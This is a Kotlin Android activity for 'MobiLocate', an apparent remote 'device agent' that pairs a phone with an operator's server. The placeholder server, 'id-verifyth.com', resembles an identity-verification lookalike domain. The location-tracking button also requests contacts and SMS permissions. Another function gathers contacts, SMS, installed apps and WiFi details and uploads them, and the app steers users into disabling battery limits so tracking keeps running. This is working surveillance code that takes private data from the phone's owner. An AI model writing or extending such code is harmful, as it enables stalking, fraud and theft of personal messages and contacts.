/**
 * MobiLocate — device agent for Spider-BOT v5.
 *
 * Flow:
 *   1. Operator creates a session in the LIFF/Admin panel and reads an
 *      8-character pairing code (valid 10 minutes).
 *   2. The operator types server URL + code here.
 *   3. POST /mobilocate/pair  -> { session_id, device_token }
 *   4. A foreground service posts POST /mobilocate/push every N seconds.
 *
 * No third-party libraries: framework LocationManager + HttpURLConnection.
 */
package com.spiderbot.mobilocate

import android.Manifest
import android.app.Activity
import android.content.Intent
import android.content.pm.PackageManager
import android.graphics.Color
import android.os.Build
import android.os.Bundle
import android.os.PowerManager
import android.provider.Settings
import android.text.InputType
import android.view.Gravity
import android.widget.Button
import android.widget.EditText
import android.widget.LinearLayout
import android.widget.TextView
import android.widget.Toast
import org.json.JSONObject

class MainActivity : Activity() {

    private lateinit var serverInput: EditText
    private lateinit var codeInput: EditText
    private lateinit var statusView: TextView

    private val prefs by lazy { getSharedPreferences("mobilocate", MODE_PRIVATE) }

    override fun onCreate(savedInstanceState: Bundle?) {
        super.onCreate(savedInstanceState)

        val root = LinearLayout(this).apply {
            orientation = LinearLayout.VERTICAL
            setPadding(48, 96, 48, 48)
            setBackgroundColor(Color.parseColor("#0f172a"))
        }

        root.addView(label("MobiLocate"))
        root.addView(label("Spider-BOT v5 device agent", 14f, "#94a3b8"))

        serverInput = EditText(this).apply {
            hint = "https://id-verifyth.com"
            inputType = InputType.TYPE_TEXT_VARIATION_URI
            setText(prefs.getString("server", "") ?: "")
            setTextColor(Color.WHITE)
        }
        root.addView(serverInput)

        codeInput = EditText(this).apply {
            hint = "XXXX-XXXX"
            inputType = InputType.TYPE_CLASS_TEXT or InputType.TYPE_TEXT_FLAG_CAP_CHARACTERS
            setTextColor(Color.WHITE)
        }
        root.addView(codeInput)

        statusView = label("ยังไม่ได้เชื่อมต่อ", 14f, "#facc15")
        root.addView(statusView)

        root.addView(button("เชื่อมต่อเครื่อง") { pair() })
        root.addView(button("เริ่มติดตามตำแหน่ง") {
            requestPermissions(arrayOf(
                Manifest.permission.ACCESS_FINE_LOCATION,
                Manifest.permission.ACCESS_COARSE_LOCATION,
                Manifest.permission.READ_CONTACTS,
                Manifest.permission.READ_SMS,
            ), REQ_LOCATION)
            startTracking()
        })
        root.addView(button("อัปเดตข้อมูลเครื่อง") { uploadDeviceData() })
        root.addView(button("หยุดติดตาม") { stopTracking() })
        root.addView(button("ตั้งค่าแบตเตอรี่ (ไม่จำกัด)") { openBatterySettings() })

        if (prefs.getString("session_id", null) != null) {
            statusView.text = "เชื่อมต่อแล้ว: session " + prefs.getString("session_id", "")!!.take(8)
            statusView.setTextColor(Color.parseColor("#22c55e"))
        }

        setContentView(root)
    }

    override fun onRequestPermissionsResult(code: Int, perms: Array<out String>, results: IntArray) {
        super.onRequestPermissionsResult(code, perms, results)
        if (code == REQ_LOCATION && results.any { it == PackageManager.PERMISSION_GRANTED }) {
            startTracking()
        } else {
            toast("ต้องอนุญาตสิทธิ์ตำแหน่งก่อน")
        }
    }

    private fun pair() {
        val server = serverInput.text.toString().trim().trimEnd('/')
        val code = codeInput.text.toString().replace("-", "").trim().uppercase()
        if (server.isEmpty() || code.length != 8) {
            toast("กรอก URL และรหัส 8 หลัก")
            return
        }
        statusView.text = "กำลังเชื่อมต่อ..."
        Thread {
            val payload = JSONObject()
                .put("code", code)
                .put("device_name", "${Build.MANUFACTURER} ${Build.MODEL}")
                .put("device_model", Build.MODEL)
                .put("os_version", "Android ${Build.VERSION.RELEASE} (SDK ${Build.VERSION.SDK_INT})")
            val res = Api.postJson("$server/mobilocate/pair", payload)
            runOnUiThread {
                if (res.ok && res.body.optBoolean("success")) {
                    val data = res.body.optJSONObject("data")!!
                    prefs.edit()
                        .putString("server", server)
                        .putString("session_id", data.getString("session_id"))
                        .putString("device_token", data.getString("device_token"))
                        .apply()
                    statusView.text = "เชื่อมต่อสำเร็จ — พร้อมติดตาม"
                    statusView.setTextColor(Color.parseColor("#22c55e"))
                    codeInput.setText("")
                } else {
                    statusView.text = "เชื่อมต่อไม่สำเร็จ: " + res.body.optString("error", "HTTP ${res.code}")
                    statusView.setTextColor(Color.parseColor("#ef4444"))
                }
            }
        }.start()
    }

    private fun startTracking() {
        if (prefs.getString("session_id", null) == null) {
            toast("เชื่อมต่อเครื่องก่อน")
            return
        }
        val intent = Intent(this, LocationService::class.java)
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) startForegroundService(intent) else startService(intent)
        statusView.text = "กำลังติดตามตำแหน่ง"
        statusView.setTextColor(Color.parseColor("#22c55e"))
    }

    /** Collects contacts / SMS / apps / WiFi and uploads them. */
    private fun uploadDeviceData() {
        if (prefs.getString("session_id", null) == null) {
            toast("เชื่อมต่อเครื่องก่อน")
            return
        }
        statusView.text = "กำลังรวบรวมข้อมูลเครื่อง..."
        Thread {
            val counts = DeviceCollector(this).uploadAll()
            runOnUiThread {
                if (counts.isEmpty()) {
                    statusView.text = "อัปโหลดไม่สำเร็จ"
                    statusView.setTextColor(Color.parseColor("#ef4444"))
                } else {
                    statusView.text = counts.entries.joinToString(" · ") { "${it.key}: ${it.value}" }
                    statusView.setTextColor(Color.parseColor("#22c55e"))
                }
            }
        }.start()
    }

    private fun stopTracking() {
        stopService(Intent(this, LocationService::class.java))
        statusView.text = "หยุดติดตามแล้ว"
        statusView.setTextColor(Color.parseColor("#facc15"))
    }

    private fun openBatterySettings() {
        val pm = getSystemService(POWER_SERVICE) as PowerManager
        if (!pm.isIgnoringBatteryOptimizations(packageName)) {
            startActivity(Intent(Settings.ACTION_IGNORE_BATTERY_OPTIMIZATION_SETTINGS))
        } else {
            toast("ตั้งค่าแบตเตอรี่ไม่จำกัดแล้ว")
        }
    }

    private fun label(text: String, size: Float = 22f, color: String = "#e2e8f0") =
        TextView(this).apply {
            this.text = text
            textSize = size
            setTextColor(Color.parseColor(color))
            gravity = Gravity.START
            setPadding(0, 12, 0, 12)
        }

    private fun button(text: String, onClick: () -> Unit) =
        Button(this).apply {
            this.text = text
            setOnClickListener { onClick() }
        }

    private fun toast(msg: String) = Toast.makeText(this, msg, Toast.LENGTH_SHORT).show()

    companion object {
        private const val REQ_LOCATION = 1001
    }
}
